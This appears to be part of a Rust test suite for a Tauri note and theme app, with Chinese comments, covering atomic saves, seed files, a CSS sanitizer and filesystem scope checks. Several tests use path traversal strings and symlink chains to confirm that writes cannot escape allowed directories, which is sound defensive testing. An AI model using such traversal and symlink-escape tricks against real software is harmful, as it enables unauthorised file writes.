    // 尤其 "../x" 這類字串不能被拿去組路徑、寫到 themes 目錄之外。
    #[test]
    fn builtin_template_rejects_unknown_id_without_touching_fs() {
        let base = fresh_test_dir("builtin_template_rejects_unknown_id_without_touching_fs");
        let themes_dir = base.join("themes");
        for id in ["office-97", "../vol-de-nuit"] {
            assert_eq!(
                write_builtin_theme_template(&themes_dir, id),
                Err("Unknown built-in theme template".to_string()),
                "{id} 應被拒絕"
            );
            assert!(!themes_dir.exists(), "{id} 被拒絕後 themes 目錄不該被建立");
            assert!(
                !base.join("vol-de-nuit-custom.css").exists(),
                "{id} 寫到 themes 目錄之外"
            );
        }
        let _ = std::fs::remove_dir_all(&base);
    }

    // 守「建立範本檔失敗被吞掉」的回歸：若有人把 create_new/write_all 那段改回
    // `let _ = std::fs::write(...)` 再回 Ok，builtin_template_reports_write_failure 照樣綠——
    // 它在 create_dir_all 就失敗，走不到寫檔那一步。這條讓 themes_dir 是已存在的唯讀目錄，
    // create_dir_all 會成功，失敗一定發生在目錄裡建檔的時候（現行實作是建立暫存檔那一步）。
    #[cfg(unix)]
    #[test]
    fn builtin_template_reports_open_failure() {
        use std::os::unix::fs::PermissionsExt;

        let base = fresh_test_dir("builtin_template_reports_open_failure");
        let themes_dir = base.join("themes");
        std::fs::create_dir_all(&themes_dir).unwrap();
        std::fs::set_permissions(&themes_dir, std::fs::Permissions::from_mode(0o555)).unwrap();

        let result = write_builtin_theme_template(&themes_dir, "vol-de-nuit");
        let leaked = themes_dir.join("vol-de-nuit-custom.css").exists();

        // 先把權限改回來再列目錄、清理；斷言放在清理之後，斷言失敗時也不會在暫存目錄留下唯讀殘骸。
        let _ = std::fs::set_permissions(&themes_dir, std::fs::Permissions::from_mode(0o755));
        let names = list_file_names(&themes_dir);
        let _ = std::fs::remove_dir_all(&base);

        assert!(result.is_err(), "唯讀目錄寫不進範本時應回 Err");
        assert!(!leaked, "寫入失敗卻在目錄裡留下 vol-de-nuit-custom.css");
        assert!(names.is_empty(), "寫入失敗後 themes 目錄應是空的，實際有: {names:?}");
    }

    // 被拒的主題列進清單，前端會切到沒有配色的主題；這條鎖定「被拒的檔不進清單、合法的照常進」。
    #[test]
    fn scan_skips_themes_rejected_by_sanitizer() {
        let base = fresh_test_dir("scan_skips_themes_rejected_by_sanitizer");
        let themes_dir = base.join("themes");
        std::fs::create_dir_all(&themes_dir).unwrap();
        let good_css = "html[data-theme=\"good\"] { --bg: #000; }";
        let bad_css = "@import url(\"https://fonts.googleapis.com/css2?family=Inter\");\nhtml[data-theme=\"bad\"] { --bg: #000; }";
        std::fs::write(themes_dir.join("good.css"), good_css).unwrap();
        std::fs::write(themes_dir.join("bad.css"), bad_css).unwrap();

        let themes = scan_custom_themes(&themes_dir);
        let ids: Vec<&str> = themes.iter().map(|t| t.id.as_str()).collect();
        assert_eq!(ids, ["good"], "被淨化器拒絕的主題進了清單");
        assert_eq!(themes[0].css_content, good_css, "合法 CSS 被改動");
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn publish_new_writes_target_without_leftover_tmp() {
        let base = fresh_test_dir("publish_new_writes_target_without_leftover_tmp");
        std::fs::create_dir_all(&base).unwrap();
        let content = "{\"greeting\": \"種子內容\"}\n";

        let result = publish_new(&base, "seed.json", content.as_bytes());
        let written = std::fs::read_to_string(base.join("seed.json"));
        let names = list_file_names(&base);
        let _ = std::fs::remove_dir_all(&base);

        result.expect("目標不存在時應發布成功");
        assert_eq!(written.expect("目標檔沒寫出來"), content, "發布的內容與輸入不符");
        assert_eq!(names, ["seed.json"], "目錄有多餘的檔（暫存檔沒清掉？）");
    }

    // 目標已存在時那多半是使用者的檔：必須回 AlreadyExists 讓呼叫端分辨，而且一個位元組都不動。
    #[test]
    fn publish_new_refuses_existing_target() {
        let base = fresh_test_dir("publish_new_refuses_existing_target");
        std::fs::create_dir_all(&base).unwrap();
        let target = base.join("seed.json");
        let user_content = "{\"greeting\": \"使用者改過的翻譯\"}\n";
        std::fs::write(&target, user_content).unwrap();

        let result = publish_new(&base, "seed.json", b"{}");
        let after = std::fs::read_to_string(&target);
        let names = list_file_names(&base);
        let _ = std::fs::remove_dir_all(&base);

        let err = result.expect_err("目標已存在時應回 Err");
        assert_eq!(err.kind(), std::io::ErrorKind::AlreadyExists, "錯誤種類不對: {err}");
        assert_eq!(after.expect("讀不到目標檔"), user_content, "既有的目標被改動");
        assert_eq!(names, ["seed.json"], "目錄有多餘的檔（暫存檔沒清掉？）");
    }

    // 舊內容刻意比新內容長：只寫入不截斷的實作會留下舊內容的尾巴，全等比對抓得到。
    #[test]
    fn replace_atomically_overwrites_existing_file() {
        let base = fresh_test_dir("replace_atomically_overwrites_existing_file");
        std::fs::create_dir_all(&base).unwrap();
        let target = base.join("codex_roots.json");
        std::fs::write(&target, "[\"舊的冊 A\", \"舊的冊 B\", \"舊的冊 C\"]").unwrap();
        let new_content = "[\"新的冊\"]";

        let result = replace_atomically(&target, new_content.as_bytes());
        let after = std::fs::read_to_string(&target);
        let names = list_file_names(&base);
        let _ = std::fs::remove_dir_all(&base);

        result.expect("覆寫既有檔應成功");
        assert_eq!(after.expect("讀不到目標檔"), new_content, "內容與新輸入不符");
        assert_eq!(names, ["codex_roots.json"], "目錄有多餘的檔（暫存檔沒清掉？）");
    }

    // 這條抓的是「退回直接寫」：目錄唯讀但目標檔本身可寫時，直接 std::fs::write 會成功改寫
    // 目標（改寫既有檔只需要檔案本身的寫入權），但暫存檔要在目錄裡新建，一定失敗。
    // 所以這裡回 Ok 或目標內容變了，就代表實作沒有走「暫存檔＋rename」。
    #[cfg(unix)]
    #[test]
    fn replace_atomically_fails_in_readonly_dir_without_touching_target() {
        use std::os::unix::fs::PermissionsExt;

        let base = fresh_test_dir("replace_atomically_fails_in_readonly_dir_without_touching_target");
        let dir = base.join("data");
        std::fs::create_dir_all(&dir).unwrap();
        let target = dir.join("codex_roots.json");
        let old = "[\"舊的冊\"]";
        std::fs::write(&target, old).unwrap();
        std::fs::set_permissions(&target, std::fs::Permissions::from_mode(0o644)).unwrap();
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o555)).unwrap();

        let result = replace_atomically(&target, b"[]");
        let after = std::fs::read_to_string(&target);
        // 對照組：確認前提成立——目標檔在唯讀目錄裡仍可開來寫，直接寫確實會得逞。
        // 只開不寫，不改內容。
        let target_writable = std::fs::OpenOptions::new().append(true).open(&target).is_ok();

        // 先把權限改回來再列目錄、清理；斷言放在清理之後，斷言失敗時也不會在暫存目錄留下唯讀殘骸。
        let _ = std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o755));
        let names = list_file_names(&dir);
        let _ = std::fs::remove_dir_all(&base);

        assert!(target_writable, "前提不成立：目標檔本身不可寫，這條測不出退回直接寫");
        assert!(result.is_err(), "唯讀目錄裡建不了暫存檔，應回 Err");
        assert_eq!(after.expect("讀不到目標檔"), old, "目標內容被改動");
        assert_eq!(names, ["codex_roots.json"], "目錄有多餘的檔（暫存檔沒清掉？）");
    }

    // 種子只補缺的：使用者改過的語言包或主題不能被內建版蓋掉；一份失敗不能拖累排在後面的。
    #[test]
    fn seed_missing_keeps_user_files_and_isolates_failures() {
        let base = fresh_test_dir("seed_missing_keeps_user_files_and_isolates_failures");
        std::fs::create_dir_all(&base).unwrap();
        let user_content = "{\"greeting\": \"使用者改過的翻譯\"}";
        std::fs::write(base.join("en.json"), user_content).unwrap();
        // 中間那份的檔名指向不存在的子目錄，暫存檔建不起來，必定失敗；放中間才驗得到後面那份照常寫。
        let seeds: &[(&str, &str)] = &[
            ("en.json", "{\"greeting\": \"內建\"}"),
            ("missing-subdir/broken.json", "{}"),
            ("ja.json", "{\"greeting\": \"こんにちは\"}"),
        ];

        let errors = seed_missing(&base, seeds);
        let en = std::fs::read_to_string(base.join("en.json"));
        let ja = std::fs::read_to_string(base.join("ja.json"));
        let names = list_file_names(&base);
        let _ = std::fs::remove_dir_all(&base);

        assert_eq!(en.expect("讀不到 en.json"), user_content, "既有的使用者檔被改動");
        assert_eq!(ja.expect("缺的種子沒種下"), seeds[2].1, "種下的內容與輸入不符");
        assert_eq!(errors.len(), 1, "應剛好一份失敗，實際: {errors:?}");
        assert!(
            errors[0].contains("missing-subdir/broken.json"),
            "錯誤沒指出是哪一份: {errors:?}"
        );
        assert_eq!(names, ["en.json", "ja.json"], "目錄有多餘的檔（暫存檔沒清掉？）");
    }

    // 寫不進磁碟時記憶體也不能變：否則這次執行看似已核准的冊，重啟後會消失；
    // 看似已移除的冊，重啟後會復活。
    #[test]
    fn update_roots_failure_leaves_set_unchanged() {
        let base = fresh_test_dir("update_roots_failure_leaves_set_unchanged");
        std::fs::create_dir_all(&base).unwrap();
        // path 的父層是一般檔案：create_dir_all 與建暫存檔都不可能成功。
        let not_a_dir = base.join("not-a-dir");
        std::fs::write(&not_a_dir, "i am a file, not a directory").unwrap();
        let path = not_a_dir.join("codex_roots.json");
        let mut set = HashSet::from([base.join("codex-a"), base.join("codex-b")]);
        let before = set.clone();

        let result = update_roots(&mut set, &path, |s| {
            s.insert(base.join("codex-new"));
            s.remove(&base.join("codex-a"));
        });
        let _ = std::fs::remove_dir_all(&base);

        assert!(result.is_err(), "寫不進白名單檔時應回 Err");
        assert_eq!(set, before, "寫入失敗後記憶體裡的白名單被改動");
    }

    // 父目錄刻意不存在：首次核准冊時 app_local_data_dir 可能還沒建立。
    #[test]
    fn update_roots_writes_set_to_disk() {
        let base = fresh_test_dir("update_roots_writes_set_to_disk");
        let path = base.join("data").join("codex_roots.json");
        let mut set = HashSet::new();

        let result = update_roots(&mut set, &path, |s| {
            s.insert(base.join("codex-a"));
            s.insert(base.join("codex-b"));
        });
        let bytes = std::fs::read(&path);
        let _ = std::fs::remove_dir_all(&base);

        result.expect("寫入白名單應成功");
        assert_eq!(
            set,
            HashSet::from([base.join("codex-a"), base.join("codex-b")]),
            "change 沒套用到記憶體裡的白名單"
        );
        let on_disk: HashSet<PathBuf> =
            serde_json::from_slice::<Vec<String>>(&bytes.expect("白名單檔沒寫出來"))
                .expect("白名單檔不是 JSON 字串陣列")
                .into_iter()
                .map(PathBuf::from)
                .collect();
        assert_eq!(on_disk, set, "磁碟上的白名單與記憶體不一致");
    }

    #[test]
    fn update_roots_overwrite_leaves_no_tmp() {
        let base = fresh_test_dir("update_roots_overwrite_leaves_no_tmp");
        std::fs::create_dir_all(&base).unwrap();
        let path = base.join("codex_roots.json");
        std::fs::write(&path, "[]").unwrap();
        let mut set = HashSet::new();

        let result = update_roots(&mut set, &path, |s| {
            s.insert(base.join("codex-a"));
        });
        let names = list_file_names(&base);
        let _ = std::fs::remove_dir_all(&base);

        result.expect("覆寫既有白名單檔應成功");
        assert_eq!(names, ["codex_roots.json"], "目錄有多餘的檔（暫存檔沒清掉？）");
    }

    // 守 persist_approved_roots 這一層有走「暫存檔＋rename」。只測共用函式的
    // replace_atomically_fails_in_readonly_dir_without_touching_target 擋不住有人把 persist
    // 裡的呼叫改回直接 std::fs::write——那樣現有測試全綠。這條讓目錄唯讀、既有白名單檔本身
    // 可寫：直接寫會成功改寫檔案（改寫既有檔只需要檔案本身的寫入權），update_roots 回 Ok、
    // set 被換掉；走暫存檔則在目錄裡新建檔那一步就失敗。
    #[cfg(unix)]
    #[test]
    fn update_roots_in_readonly_dir_keeps_old_file_and_set() {
        use std::os::unix::fs::PermissionsExt;

        let base = fresh_test_dir("update_roots_in_readonly_dir_keeps_old_file_and_set");
        let dir = base.join("data");
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("codex_roots.json");
        let old = "[\"舊的冊\"]";
        std::fs::write(&path, old).unwrap();
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o644)).unwrap();
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o555)).unwrap();
        let mut set = HashSet::from([base.join("codex-a")]);
        let before = set.clone();

        let result = update_roots(&mut set, &path, |s| {
            s.insert(base.join("codex-new"));
        });
        let after = std::fs::read_to_string(&path);
        // 對照組：確認前提成立——白名單檔在唯讀目錄裡仍可開來寫，直接寫確實會得逞。
        // 只開不寫，不改內容。
        let target_writable = std::fs::OpenOptions::new().append(true).open(&path).is_ok();

        // 先把權限改回來再列目錄、清理；斷言放在清理之後，斷言失敗時也不會在暫存目錄留下唯讀殘骸。
        let _ = std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o755));
        let names = list_file_names(&dir);
        let _ = std::fs::remove_dir_all(&base);

        assert!(target_writable, "前提不成立：白名單檔本身不可寫，這條測不出退回直接寫");
        assert!(result.is_err(), "唯讀目錄裡建不了暫存檔，應回 Err");
        assert_eq!(set, before, "寫入失敗後記憶體裡的白名單被改動");
        assert_eq!(after.expect("讀不到白名單檔"), old, "白名單檔內容被改動");
        assert_eq!(names, ["codex_roots.json"], "目錄有多餘的檔（暫存檔沒清掉？）");
    }

    // 守「種子不跟著 symlink 寫到別處」。語言包與主題目錄是使用者可寫的（UI 有開資料夾入口），
    // 種子檔名的位置可能是一個 dangling symlink。exists() 會跟隨 symlink，對 dangling 的回
    // false，所以快速路徑擋不住；若 seed_missing 退回直接 std::fs::write，寫入會跟著 symlink
    // 在目錄外建出它指向的檔，這條就會紅。publish_new 的 hard_link 不跟隨目的地的 symlink：
    // 名字已被占用就回 AlreadyExists，seed_missing 當成跳過。
    #[cfg(unix)]
    #[test]
    fn seed_missing_does_not_write_through_dangling_symlink() {
        let base = fresh_test_dir("seed_missing_does_not_write_through_dangling_symlink");
        let dir = base.join("locales");
        std::fs::create_dir_all(&dir).unwrap();
        let elsewhere = base.join("elsewhere.json");
        let link = dir.join("en.json");
        std::os::unix::fs::symlink(&elsewhere, &link).unwrap();

        let errors = seed_missing(&dir, &[("en.json", "{\"greeting\": \"內建\"}")]);
        let leaked = elsewhere.exists();
        let link_target = std::fs::read_link(&link);
        let names = list_file_names(&dir);
        let _ = std::fs::remove_dir_all(&base);

        assert!(!leaked, "種子跟著 symlink 寫到了目錄外");
        assert!(errors.is_empty(), "名字已被 symlink 占用應算跳過，不算失敗，實際: {errors:?}");
        assert_eq!(
            link_target.expect("symlink 不見了或被換成一般檔"),
            elsewhere,
            "symlink 被改動"
        );
        assert_eq!(names, ["en.json"], "目錄有多餘的檔（暫存檔沒清掉？）");
    }

    // ----- Markdown 存檔 -----

    const OLD_NOTE: &str = "# 舊內容\n\n這份比新內容長，沒截斷或寫一半都看得出來。\n";
    const NEW_NOTE: &str = "# 新內容\n";

    // 建一個裝著 note.md（舊內容）的測試目錄，回傳（目錄, note.md）。
    fn dir_with_note(test_name: &str) -> (PathBuf, PathBuf) {
        let base = fresh_test_dir(test_name);
        std::fs::create_dir_all(&base).unwrap();
        // macOS 的暫存目錄本身在 symlink 底下（/var → /private/var），先取真實路徑，斷言才好比對。
        let base = base.canonicalize().unwrap();
        let note = base.join("note.md");
        std::fs::write(&note, OLD_NOTE).unwrap();
        (base, note)
    }

    fn read(path: &std::path::Path) -> String {
        std::fs::read_to_string(path).unwrap_or_else(|e| panic!("讀不到 {}: {e}", path.display()))
    }

    // 模擬寫到一半磁碟出錯：先真的寫進前半段，再回錯。
    fn failing_write(
        kind: std::io::ErrorKind,
    ) -> impl Fn(&mut std::fs::File, &[u8]) -> std::io::Result<()> {
        move |file, bytes| {
            file.write_all(&bytes[..bytes.len() / 2])?;
            Err(kind.into())
        }
    }

    // PermissionDenied 也在內：寫入階段的錯誤不論種類都不能退回直接寫入，只有建檔與換檔可以。
    #[test]
    fn save_write_failure_leaves_original_untouched() {
        use std::io::ErrorKind;
        let (base, note) = dir_with_note("save_write_failure_leaves_original_untouched");
        for kind in [ErrorKind::StorageFull, ErrorKind::Other, ErrorKind::PermissionDenied] {
            let steps = SaveSteps { write: &failing_write(kind), ..SAVE_STEPS };

            let err = save_file(&note, NEW_NOTE.as_bytes(), &steps).expect_err("寫入失敗應回 Err");
            assert_eq!(err.kind(), kind);
            assert_eq!(read(&note), OLD_NOTE, "{kind:?}: 原檔被改動");
            assert_eq!(list_file_names(&base), ["note.md"], "{kind:?}: 留下暫存檔");

            save_file(&base.join("new.md"), NEW_NOTE.as_bytes(), &steps).expect_err("應回 Err");
            assert_eq!(list_file_names(&base), ["note.md"], "{kind:?}: 留下寫一半的新檔");
        }
        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn save_replaces_existing_and_creates_missing_file() {
        let (base, note) = dir_with_note("save_replaces_existing_and_creates_missing_file");
        let created = base.join("另存.md");

        save_file(&note, NEW_NOTE.as_bytes(), &SAVE_STEPS).expect("覆寫應成功");
        save_file(&created, NEW_NOTE.as_bytes(), &SAVE_STEPS).expect("建立新檔應成功");
        assert_eq!(read(&note), NEW_NOTE);
        assert_eq!(read(&created), NEW_NOTE);

        save_file(&note, b"", &SAVE_STEPS).expect("存成空檔應成功");
        assert_eq!(read(&note), "");
        assert_eq!(list_file_names(&base), ["note.md", "另存.md"], "目錄有多餘的檔");
        let _ = std::fs::remove_dir_all(&base);
    }

    // 換檔的那一刻，暫存檔必須已經是完整的新內容，而原檔還是舊的。
    #[test]
    fn save_swaps_in_a_complete_file() {
        let (base, note) = dir_with_note("save_swaps_in_a_complete_file");
        let swapped = std::cell::Cell::new(false);
        let rename = |from: &std::path::Path, to: &std::path::Path| {
            assert_eq!(read(from), NEW_NOTE, "換檔時暫存檔還不完整");
            assert_eq!(read(to), OLD_NOTE, "換檔之前原檔就被動過");
            assert_eq!(from.parent(), to.parent(), "暫存檔不在同一個目錄");
            swapped.set(true);
            std::fs::rename(from, to)
        };

        save_file(&note, NEW_NOTE.as_bytes(), &SaveSteps { rename: &rename, ..SAVE_STEPS }).unwrap();
        assert!(swapped.get(), "沒有走換檔");
        assert_eq!(read(&note), NEW_NOTE);
        let _ = std::fs::remove_dir_all(&base);
    }

    // 換檔被拒時：權限類退回直接寫入，其他錯誤原檔不動。
    #[test]
    fn save_falls_back_only_when_rename_is_denied() {
        use std::io::ErrorKind;
        let (base, note) = dir_with_note("save_falls_back_only_when_rename_is_denied");
        for kind in [ErrorKind::StorageFull, ErrorKind::Other] {
            let rename = |_: &std::path::Path, _: &std::path::Path| Err(kind.into());
            let steps = SaveSteps { rename: &rename, ..SAVE_STEPS };
            let err = save_file(&note, NEW_NOTE.as_bytes(), &steps).expect_err("應回 Err");
            assert_eq!(err.kind(), kind);
            assert_eq!(read(&note), OLD_NOTE, "{kind:?}: 原檔被改動");
            assert_eq!(list_file_names(&base), ["note.md"], "{kind:?}: 留下暫存檔");
        }

        let denied = |_: &std::path::Path, _: &std::path::Path| Err(ErrorKind::PermissionDenied.into());
        save_file(&note, NEW_NOTE.as_bytes(), &SaveSteps { rename: &denied, ..SAVE_STEPS })
            .expect("換檔被拒應退回直接寫入");
        assert_eq!(read(&note), NEW_NOTE);
        assert_eq!(list_file_names(&base), ["note.md"], "退回後留下暫存檔");
        let _ = std::fs::remove_dir_all(&base);
    }

    #[cfg(unix)]
    #[test]
    fn save_falls_back_when_directory_refuses_temp_file() {
        use std::os::unix::fs::PermissionsExt;
        let (base, note) = dir_with_note("save_falls_back_when_directory_refuses_temp_file");
        std::fs::set_permissions(&base, std::fs::Permissions::from_mode(0o555)).unwrap();

        let result = save_file(&note, NEW_NOTE.as_bytes(), &SAVE_STEPS);
        let new_file = save_file(&base.join("new.md"), NEW_NOTE.as_bytes(), &SAVE_STEPS);

        // 先還原權限再斷言，失敗時才不會留下刪不掉的唯讀目錄。
        std::fs::set_permissions(&base, std::fs::Permissions::from_mode(0o755)).unwrap();
        let after = read(&note);
        let names = list_file_names(&base);
        let _ = std::fs::remove_dir_all(&base);

        result.expect("資料夾唯讀但檔案可寫，應仍存得了");
        assert_eq!(after, NEW_NOTE);
        assert!(new_file.is_err(), "唯讀資料夾裡建不了新檔");
        assert_eq!(names, ["note.md"]);
    }

    // rename 只看資料夾權限，不擋的話唯讀檔會被悄悄換掉。
    #[test]
    fn save_refuses_readonly_file() {
        let (base, note) = dir_with_note("save_refuses_readonly_file");
        let writable = std::fs::metadata(&note).unwrap().permissions();
        let mut readonly = writable.clone();
        readonly.set_readonly(true);
        std::fs::set_permissions(&note, readonly).unwrap();

        let result = save_file(&note, NEW_NOTE.as_bytes(), &SAVE_STEPS);
        let after = read(&note);
        let still_readonly = std::fs::metadata(&note).unwrap().permissions().readonly();
        let names = list_file_names(&base);
        // Windows 刪不掉唯讀檔，先還原再清理。
        let _ = std::fs::set_permissions(&note, writable);
        let _ = std::fs::remove_dir_all(&base);

        let err = result.expect_err("唯讀檔應拒絕");
        assert_eq!(err.kind(), std::io::ErrorKind::PermissionDenied);
        assert_eq!(after, OLD_NOTE, "唯讀檔被改動");
        assert!(still_readonly, "唯讀屬性被拿掉");
        assert_eq!(names, ["note.md"]);
    }

    // 檔名上限多半是 255 bytes：這個檔名 243 bytes，再加前後綴就會超過。
    #[test]
    fn save_handles_long_file_name() {
        let (base, _) = dir_with_note("save_handles_long_file_name");
        let long = base.join(format!("{}.md", "字".repeat(80)));
        let swapped = std::cell::Cell::new(0);
        let rename = |from: &std::path::Path, to: &std::path::Path| {
            swapped.set(swapped.get() + 1);
            std::fs::rename(from, to)
        };
        let steps = SaveSteps { rename: &rename, ..SAVE_STEPS };

        save_file(&long, OLD_NOTE.as_bytes(), &steps).expect("長檔名建立失敗");
        save_file(&long, NEW_NOTE.as_bytes(), &steps).expect("長檔名覆寫失敗");
        assert_eq!(read(&long), NEW_NOTE);
        assert_eq!(swapped.get(), 2, "長檔名沒有走換檔");
        let _ = std::fs::remove_dir_all(&base);
    }

    // 相對連結、多層連結、指向還不存在的檔：連結都要留著，寫到它最後指向的檔。
    #[cfg(unix)]
    #[test]
    fn save_writes_through_symlinks() {
        use std::os::unix::fs::symlink;
        let (base, note) = dir_with_note("save_writes_through_symlinks");
        let links = base.join("links");
        std::fs::create_dir(&links).unwrap();
        let cases = [
            ("absolute.md", note.clone(), note.clone()),
            ("relative.md", PathBuf::from("../note.md"), note.clone()),
            ("chain.md", PathBuf::from("relative.md"), note.clone()),
            ("dangling.md", PathBuf::from("../created.md"), base.join("created.md")),
        ];
        for (name, points_to, real) in cases {
            let link = links.join(name);
            symlink(&points_to, &link).unwrap();
            if real == note {
                std::fs::write(&note, OLD_NOTE).unwrap();
            }

            let target = resolve_save_target(&link).unwrap();
            assert_eq!(target, real, "{name}: 解析到錯的檔");
            save_file(&target, NEW_NOTE.as_bytes(), &SAVE_STEPS).unwrap();

            assert_eq!(std::fs::read_link(&link).expect("連結不見了"), points_to, "{name}");
            assert_eq!(read(&real), NEW_NOTE, "{name}: 沒寫到連結指向的檔");
        }
        symlink("loop.md", links.join("loop.md")).unwrap();
        assert!(resolve_save_target(&links.join("loop.md")).is_err(), "繞圈的連結應拒絕");
        let _ = std::fs::remove_dir_all(&base);
    }

    #[cfg(target_os = "macos")]
    fn run(cmd: &str, args: &[&str], path: &std::path::Path) -> String {
        let out = std::process::Command::new(cmd).args(args).arg(path).output().unwrap();
        assert!(out.status.success(), "{cmd} {args:?}: {}", String::from_utf8_lossy(&out.stderr));
        String::from_utf8(out.stdout).unwrap()
    }

    #[cfg(target_os = "macos")]
    #[test]
    fn save_keeps_permissions_and_extended_attributes() {
        use std::os::{macos::fs::FileTimesExt, unix::fs::{MetadataExt, PermissionsExt}};
        const TAGS: &str = "com.apple.metadata:_kMDItemUserTags";
        let (base, note) = dir_with_note("save_keeps_permissions_and_extended_attributes");
        run("/usr/bin/xattr", &["-w", TAGS, "紅色"], &note);
        run("/bin/chmod", &["+a", "group:everyone allow read"], &note);
        // everyone（gid 12）人人都在裡面，跟暫存目錄的預設群組不同。
        std::os::unix::fs::chown(&note, None, Some(12)).unwrap();
        std::fs::set_permissions(&note, std::fs::Permissions::from_mode(0o640)).unwrap();
        // 建立日期早於修改日期：兩者相同的話，系統會自動把建立日期往前拉，測不出有沒有保留。
        let day = |n: u64| std::time::UNIX_EPOCH + std::time::Duration::from_secs(86_400 * n);
        let times = std::fs::FileTimes::new().set_created(day(18_000)).set_modified(day(19_000));
        std::fs::File::options().write(true).open(&note).unwrap().set_times(times).unwrap();
        let before = std::fs::metadata(&note).unwrap();

        save_file(&note, NEW_NOTE.as_bytes(), &SAVE_STEPS).unwrap();

        let after = std::fs::metadata(&note).unwrap();
        let tags = run("/usr/bin/xattr", &["-p", TAGS], &note);
        let acl = run("/bin/ls", &["-le"], &note);
        let _ = std::fs::remove_dir_all(&base);
        assert_ne!(after.ino(), before.ino(), "沒有走換檔，這條測不到東西");
        assert_eq!(after.mode(), before.mode(), "權限變了");
        assert_eq!(after.gid(), before.gid(), "群組變了");
        assert_eq!(after.created().unwrap(), before.created().unwrap(), "建立日期變了");
        assert!(after.modified().unwrap() > before.modified().unwrap(), "修改日期沒更新");
        assert_eq!(tags.trim_end(), "紅色", "Finder 標籤不見了");
        assert!(acl.contains("group:everyone allow read"), "ACL 不見了: {acl}");
    }

    // ACL 禁止刪除的檔不能被換掉，而且那條 ACL 搬到暫存檔之後，連暫存檔都刪不掉。
    #[cfg(target_os = "macos")]
    #[test]
    fn save_undeletable_file_leaves_no_temp_file() {
        let (base, note) = dir_with_note("save_undeletable_file_leaves_no_temp_file");
        run("/bin/chmod", &["+a", "group:everyone deny delete"], &note);

        let result = save_file(&note, NEW_NOTE.as_bytes(), &SAVE_STEPS);
        let after = read(&note);
        let names = list_file_names(&base);
        for name in &names {
            run("/bin/chmod", &["-N"], &base.join(name));
        }
        let _ = std::fs::remove_dir_all(&base);

        result.expect("檔案可寫，應仍存得了");
        assert_eq!(after, NEW_NOTE);
        assert_eq!(names, ["note.md"], "留下刪不掉的暫存檔");
    }

    // ----- 存檔的權限邊界：直接呼叫 command 本體，scope 是 plugin-fs 建的真貨 -----

    fn app_with_fs_scope() -> tauri::App<tauri::test::MockRuntime> {
        tauri::test::mock_builder()
            .plugin(tauri_plugin_fs::init())
            .build(tauri::test::mock_context(tauri::test::noop_assets()))
            .unwrap()
    }

    fn save_via_command(
        app: &tauri::App<tauri::test::MockRuntime>,
        path: &std::path::Path,
    ) -> Result<(), String> {
        let path = tauri::path::SafePathBuf::new(path.to_path_buf())?;
        save_markdown_file(app.handle().clone(), path, NEW_NOTE.into())
    }

    #[test]
    fn save_command_writes_only_allowed_paths() {
        let (base, note) = dir_with_note("save_command_writes_only_allowed_paths");
        let app = app_with_fs_scope();
        let secret = base.join("secret.md");
        std::fs::write(&secret, OLD_NOTE).unwrap();
        let new = base.join("new.md");
        app.fs_scope().allow_file(&note).unwrap();

        for path in [&secret, &new] {
            let err = save_via_command(&app, path).expect_err("範圍外應拒絕");
            assert!(err.contains("forbidden path"), "拒絕的理由不對: {err}");
        }
        assert!(save_via_command(&app, &base.join("x/../note.md")).is_err(), "含 .. 的路徑應拒絕");
        assert_eq!(read(&secret), OLD_NOTE, "範圍外的檔被改動");
        assert_eq!(read(&note), OLD_NOTE);
        assert_eq!(list_file_names(&base), ["note.md", "secret.md"], "拒絕之後仍寫了東西");

        save_via_command(&app, &note).expect("範圍內應存得了");
        assert_eq!(read(&note), NEW_NOTE);
        app.fs_scope().allow_file(&new).unwrap(); // 另存新檔：dialog 授權時檔還不存在
        save_via_command(&app, &new).expect("授權過的新檔應存得了");
        assert_eq!(read(&new), NEW_NOTE);

        app.fs_scope().forbid_file(&note).unwrap();
        assert!(save_via_command(&app, &note).is_err(), "明確禁止的路徑應拒絕");
        let _ = std::fs::remove_dir_all(&base);
    }

    // hop.md → middle.md → 範圍外還不存在的檔：scope 只追一層連結，看到的 middle.md 在範圍內就放行；
    // linkdir/new.md：檔還不存在時 scope 只比字面路徑，不會發現資料夾是連結。兩者都要靠解析後再驗一次。
    #[cfg(unix)]
    #[test]
    fn save_command_does_not_follow_symlinks_out_of_scope() {
        use std::os::unix::fs::symlink;
        let (base, secret) = dir_with_note("save_command_does_not_follow_symlinks_out_of_scope");
        let app = app_with_fs_scope();
        let outside = base.join("outside");
        let inside = base.join("inside");
        std::fs::create_dir(&outside).unwrap();
        std::fs::create_dir(&inside).unwrap();
        app.fs_scope().allow_directory(&inside, true).unwrap();
        symlink(&secret, inside.join("existing.md")).unwrap();
        symlink(outside.join("a.md"), inside.join("dangling.md")).unwrap();
        symlink(outside.join("b.md"), inside.join("middle.md")).unwrap();
        symlink(inside.join("middle.md"), inside.join("hop.md")).unwrap();
        symlink(&outside, inside.join("linkdir")).unwrap();

        for name in ["existing.md", "dangling.md", "hop.md", "linkdir/new.md"] {
            assert!(save_via_command(&app, &inside.join(name)).is_err(), "{name} 應拒絕");
        }
        assert!(
            app.fs_scope().is_allowed(inside.join("hop.md"))
                && app.fs_scope().is_allowed(inside.join("linkdir/new.md")),
            "前提不成立：scope 自己就擋下了，這條測不到第二次檢查"
        );
        assert_eq!(read(&secret), OLD_NOTE, "範圍外的檔被改動");
        assert!(list_file_names(&outside).is_empty(), "寫到範圍外");

        let real = inside.join("real.md");
        std::fs::write(&real, OLD_NOTE).unwrap();
        let link = inside.join("link.md");
        symlink(&real, &link).unwrap();
        save_via_command(&app, &link).expect("連結與目標都在範圍內，應存得了");
        assert_eq!(read(&real), NEW_NOTE);
        assert!(link.is_symlink(), "連結被換成一般檔");

        // scope 看不懂相對連結（拿行程的工作目錄去解），writeTextFile 因此會拒絕。
        // 解析後的檔雖然在範圍內，也要一起拒絕：新 command 不能比 writeTextFile 寬。
        std::fs::write(&real, OLD_NOTE).unwrap();
        let relative = inside.join("relative.md");
        symlink("real.md", &relative).unwrap();
        assert!(!app.fs_scope().is_allowed(&relative), "前提不成立：scope 放行了相對連結");
        assert!(save_via_command(&app, &relative).is_err(), "writeTextFile 會拒絕的路徑被放行");
        assert_eq!(read(&real), OLD_NOTE);
